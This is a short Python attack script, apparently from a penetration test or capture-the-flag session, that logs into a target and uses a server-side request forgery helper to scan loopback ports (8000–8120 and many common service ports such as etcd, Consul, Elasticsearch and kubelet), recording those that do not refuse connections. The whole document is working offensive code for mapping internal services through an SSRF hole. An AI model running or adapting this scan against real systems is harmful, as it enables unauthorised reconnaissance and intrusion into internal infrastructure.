from h import login, ssrf
s=login()
hits=[]
for port in list(range(8000,8121))+[5000,5005,5555,6000,7000,7100,7200,7300,7400,7500,7600,7700,7800,7900,8086,8087,8088,8089,8090,8181,8443,8888,9000,9090,9200,9999,10000,10250,18080,28080,3000,4000,6000,1521,2379,8500,8600,8848]:
    m=ssrf(s, f"http://127.1:{port}/")
    e=m.get("error",""); b=m.get("body","")
    if "refused" not in e:
        print(port, m.get("status"), (b or e)[:80].replace("\n"," "))
        hits.append(port)
print("HITS", hits)
